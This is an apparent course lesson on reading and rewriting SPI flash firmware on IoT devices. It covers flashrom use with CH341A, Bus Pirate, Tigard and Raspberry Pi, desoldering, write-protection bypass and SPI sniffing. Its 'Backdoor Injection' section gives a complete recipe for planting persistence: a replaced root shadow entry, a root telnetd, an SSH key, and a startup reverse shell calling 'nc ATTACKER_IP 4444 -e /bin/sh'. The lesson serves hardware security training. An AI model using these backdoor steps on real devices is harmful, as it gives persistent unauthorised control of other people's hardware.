# SPI Flash Attacks

## Learning Objectives
- Identify SPI flash memory chips on IoT device PCBs
- Read firmware directly from SPI flash using multiple tools
- Write modified firmware back to SPI flash
- Perform in-circuit and off-circuit flash operations
- Understand SPI protocol at the signal level

---

## 2.1 SPI Flash Fundamentals

SPI (Serial Peripheral Interface) flash memory stores the firmware on most IoT devices. Direct SPI flash reading is the **most reliable method for firmware extraction** -- it works even when UART is disabled and JTAG is locked down.

### SPI Protocol Basics

```
SPI uses 4 signals:
┌──────────┐                    ┌──────────┐
│          │─── MOSI ──────────▶│          │
│  Master  │◀── MISO ───────────│  Slave   │
│ (Reader) │─── SCK  ──────────▶│ (Flash)  │
│          │─── CS   ──────────▶│          │
└──────────┘                    └──────────┘

MOSI = Master Out, Slave In (data to flash)
MISO = Master In, Slave Out (data from flash)
SCK  = Serial Clock (synchronization)
CS   = Chip Select (active LOW -- selects the chip)

SPI Flash SOIC-8 Pinout:
     ┌───────────┐
 CS ─┤1    ●    8├─ VCC (3.3V)
 DO ─┤2         7├─ HOLD# (tie to VCC)
 WP ─┤3         6├─ CLK
GND ─┤4         5├─ DI
     └───────────┘

Pin 1 indicator: dot on package or notch on one end
CS = Chip Select (active low)
DO = Data Out (MISO)  
WP = Write Protect (tie to VCC to disable protection)
DI = Data In (MOSI)
CLK = Clock (SCK)
HOLD# = Hold (tie to VCC)
```

### Common SPI Flash Commands

```
Standard SPI flash command set:
┌──────────┬──────┬───────────────────────────┐
│ Command  │ Hex  │ Description               │
├──────────┼──────┼───────────────────────────┤
│ RDID     │ 0x9F │ Read JEDEC ID             │
│ READ     │ 0x03 │ Read data                 │
│ FAST READ│ 0x0B │ Fast read with dummy byte │
│ PP       │ 0x02 │ Page Program (write)      │
│ SE       │ 0x20 │ Sector Erase (4KB)        │
│ BE       │ 0xD8 │ Block Erase (64KB)        │
│ CE       │ 0xC7 │ Chip Erase (entire chip)  │
│ WREN     │ 0x06 │ Write Enable              │
│ WRDI     │ 0x04 │ Write Disable             │
│ RDSR     │ 0x05 │ Read Status Register      │
│ WRSR     │ 0x01 │ Write Status Register     │
└──────────┴──────┴───────────────────────────┘
```

---

## 2.2 SPI Flash Reading Tools

### Tool 1: CH341A USB Programmer ($5-15)

The cheapest and most popular SPI flash programmer:

```bash
# Install flashrom
sudo apt install flashrom

# Connect CH341A to SPI flash chip using SOIC clip
# Make sure device is POWERED OFF (or VCC isolated)

# Step 1: Detect the chip
sudo flashrom -p ch341a_spi
# Output: Found Winbond flash chip "W25Q128.V" (16384 kB, SPI)

# Step 2: Read the firmware (ALWAYS read twice!)
sudo flashrom -p ch341a_spi -r dump1.bin
sudo flashrom -p ch341a_spi -r dump2.bin

# Step 3: Verify reads match
md5sum dump1.bin dump2.bin
# If hashes don't match → bad connection, retry!
# d41d8cd98f00b204e9800998ecf8427e  dump1.bin
# d41d8cd98f00b204e9800998ecf8427e  dump2.bin  ← Must match!

# Step 4: Write modified firmware back
sudo flashrom -p ch341a_spi -w modified_firmware.bin

# Specify chip explicitly if auto-detection fails
sudo flashrom -p ch341a_spi -c "W25Q128.V" -r dump.bin
```

**CH341A voltage warning:**
```
⚠️  CRITICAL: Many CH341A programmers output 5V on VCC!
    Most SPI flash chips are 3.3V -- 5V will DAMAGE them!
    
    Solutions:
    1. Buy a 3.3V modified CH341A (recommended)
    2. Mod your CH341A: Replace the 3.3V regulator
       or cut the VCC trace and supply external 3.3V
    3. Use a level shifter between CH341A and flash
    4. Don't connect VCC and power the device separately
```

### Tool 2: Bus Pirate

```bash
# Connect Bus Pirate to SPI flash
# Bus Pirate → Flash Chip
# MOSI       → DI (pin 5)
# MISO       → DO (pin 2)
# CLK        → CLK (pin 6)
# CS         → CS (pin 1)
# 3.3V       → VCC (pin 8) [optional]
# GND        → GND (pin 4)

# Read with flashrom via Bus Pirate
sudo flashrom -p buspirate_spi:dev=/dev/ttyUSB0,spispeed=1M -r dump.bin

# Note: Bus Pirate SPI is SLOW (~30 min for 16MB)
# Good for verification, CH341A is faster for large reads
```

### Tool 3: Tigard

```bash
# Tigard is faster and more reliable than Bus Pirate
# Uses FTDI FT2232H chip

# Connect Tigard to SPI flash
# Set Tigard mode switch to SPI

sudo flashrom -p ft2232_spi:type=2232H,port=A,divisor=4 -r dump.bin

# Or use OpenOCD for SPI operations
openocd -f interface/ftdi/tigard.cfg \
        -c "adapter speed 1000" \
        -c "flash read_image dump.bin 0 0x1000000"
```

### Tool 4: Raspberry Pi GPIO

```bash
# Enable SPI on Raspberry Pi
sudo raspi-config  # Enable SPI under Interface Options

# Connect RPi to SPI flash
# RPi GPIO  → Flash Chip
# GPIO 10   → DI (MOSI)
# GPIO 9    → DO (MISO)
# GPIO 11   → CLK
# GPIO 8    → CS
# 3.3V      → VCC
# GND       → GND

# Read with flashrom
sudo flashrom -p linux_spi:dev=/dev/spidev0.0,spispeed=1000 -r dump.bin
```

---

## 2.3 In-Circuit vs Off-Circuit Reading

### In-Circuit Reading (Preferred)

Reading the chip while it's still soldered to the PCB:

```
Advantages:
✓ No desoldering required
✓ Non-destructive
✓ Repeatable
✓ Lower skill requirement

Challenges:
✗ Other components on the SPI bus may interfere
✗ Main processor may drive SPI lines
✗ Power management can be complex

Solutions for interference:
1. POWER OFF the device (most important!)
   - If the main CPU is powered, it may drive the SPI bus
   - Pull the power connector or remove battery

2. If power-off doesn't work, try:
   - Hold the CPU in reset (pull RESET pin low)
   - Isolate the flash chip's VCC from the rest of the circuit
     (carefully cut trace, add jumper wire for reconnection)

3. Use the SOIC test clip:
   ┌──────────────────┐
   │    SOIC-8 Clip    │
   │  ┌──────────────┐ │
   │  │ Flash Chip   │ │
   │  │  ┌────────┐  │ │
   │  │  │ W25Q128│  │ │◀── Clip grabs all 8 pins
   │  │  └────────┘  │ │
   │  └──────────────┘ │
   └──────────────────┘
        │││││││││
        Connected to CH341A / Bus Pirate / Tigard
```

### Off-Circuit Reading (Desoldering Required)

When in-circuit reading fails:

```
When to desolder:
- Other chips on SPI bus cause interference
- PCB design prevents good clip contact
- Multi-die package (flash inside SoC package)
- Need to swap flash chip with modified version

Desoldering techniques:

1. HOT AIR REWORK (Recommended)
   - Set temperature to 300-350°C
   - Apply flux generously
   - Heat evenly from above
   - Lift chip with tweezers when solder melts
   - Clean pads with solder wick

2. CHIP REMOVAL WITH SOLDER
   - Add leaded solder to all pins (lowers melting point)
   - Apply flux
   - Drag soldering iron across all pins
   - Lift chip carefully

After removal:
- Place chip in SOIC-8 socket adapter
- Connect socket to CH341A
- Read with flashrom
- After modification, solder chip back or solder new chip
```

---

## 2.4 Firmware Modification via SPI

### Backdoor Injection

```bash
# 1. Read original firmware
sudo flashrom -p ch341a_spi -r original.bin

# 2. Extract filesystem
binwalk -e original.bin
cd _original.bin.extracted/

# 3. Find and modify the root filesystem
# Usually squashfs:
unsquashfs squashfs-root.img
cd squashfs-root/

# 4. Add backdoor (examples):

# Add root password (password: "toor")
echo 'root:$1$xyz$abc123hash:0:0:root:/root:/bin/sh' > etc/shadow

# Enable telnet
echo "ttyS0::respawn:/sbin/telnetd -l /bin/sh" >> etc/inittab

# Add SSH key
mkdir -p root/.ssh
echo "ssh-rsa AAAA... your@key" >> root/.ssh/authorized_keys

# Add reverse shell to startup
echo "#!/bin/sh" > etc/init.d/backdoor
echo "nc ATTACKER_IP 4444 -e /bin/sh &" >> etc/init.d/backdoor
chmod +x etc/init.d/backdoor
ln -s /etc/init.d/backdoor etc/rc.d/S99backdoor

# 5. Repack filesystem
mksquashfs squashfs-root/ new_squashfs.img -comp xz

# 6. Rebuild firmware image
# Replace old squashfs in firmware with new one
# (Use dd or Python script to patch at correct offset)
python3 -c "
import struct
orig = open('original.bin', 'rb').read()
new_fs = open('new_squashfs.img', 'rb').read()
offset = orig.find(b'hsqs')  # squashfs magic
print(f'squashfs at offset: {hex(offset)}')
modified = orig[:offset] + new_fs + orig[offset+len(new_fs):]
open('modified.bin', 'wb').write(modified)
"

# 7. Write modified firmware back
sudo flashrom -p ch341a_spi -w modified.bin

# 8. Power on device -- backdoor is now active!
```

### Write Protection Bypass

```bash
# Some flash chips have write protection enabled
# Check status register
sudo flashrom -p ch341a_spi -r /dev/null
# "Chip write protection is enabled"

# Method 1: Clear write protect bits in status register
# Using Bus Pirate in SPI mode:
SPI> [0x06]        # Write Enable (WREN)
SPI> [0x01 0x00]   # Write Status Register, clear all protect bits

# Method 2: Connect WP pin to VCC
# WP (Write Protect) pin is active LOW
# Tying it HIGH (3.3V) disables hardware write protection

# Method 3: Use flashrom force flag
sudo flashrom -p ch341a_spi -w modified.bin --force

# Method 4: Some chips have OTP (One-Time Programmable) bits
# These cannot be cleared -- chip may need replacement
```

---

## 2.5 SPI Protocol Analysis

### Sniffing SPI Communication

```bash
# Use logic analyzer to capture SPI traffic between CPU and flash

# Connect logic analyzer:
# CH0 → CLK
# CH1 → MOSI (DI)
# CH2 → MISO (DO)
# CH3 → CS

# In PulseView:
# 1. Set sample rate to 10-50 MHz (must be 4x+ the SPI clock)
# 2. Set trigger on CS falling edge
# 3. Add SPI decoder:
#    - CLK → CH0
#    - MOSI → CH1
#    - MISO → CH2
#    - CS → CH3
#    - Clock polarity: 0 (CPOL=0)
#    - Clock phase: 0 (CPHA=0)
#    - Bit order: MSB first
#    - Word size: 8

# What you'll see:
# CS goes LOW → communication starts
# MOSI: 0x03 0x00 0x00 0x00 → READ command at address 0x000000
# MISO: data bytes from flash
# CS goes HIGH → communication ends

# This reveals:
# - What data the CPU reads at boot
# - Firmware integrity check routines
# - Where keys/credentials are stored in flash
# - OTA update flash write patterns
```

---

## Exercises

### Exercise 2.1: SPI Flash Identification
1. Open an IoT device and locate the SPI flash chip
2. Read the chip markings (manufacturer, part number)
3. Find the datasheet and confirm the pinout
4. Determine the chip capacity and interface

### Exercise 2.2: Firmware Dump
1. Connect a CH341A programmer with SOIC-8 clip
2. Use flashrom to detect the chip
3. Read the firmware twice and verify hashes match
4. Analyze the dump with binwalk

### Exercise 2.3: Firmware Modification
1. Extract the filesystem from the firmware dump
2. Add a known password hash to /etc/shadow
3. Repack the filesystem
4. Write the modified firmware back to the chip
5. Boot the device and verify your changes work

---

## Key Takeaways
- SPI flash reading is the most reliable firmware extraction method
- Always read twice and verify hashes match
- CH341A is cheap ($5) but watch out for 5V voltage issues
- In-circuit reading with SOIC clip works most of the time
- Firmware modification via SPI flash enables persistent backdoors
- Write protection can usually be bypassed

## Next Lesson
[JTAG/SWD Debugging](jtag-swd-debugging.md) -- Full processor control through debug interfaces.

---

## References
- Flashrom: https://www.flashrom.org/
- SPI Flash Tutorial: https://learn.sparkfun.com/tutorials/serial-peripheral-interface-spi
- CH341A Programmer Guide: https://github.com/boseji/CH341-Store
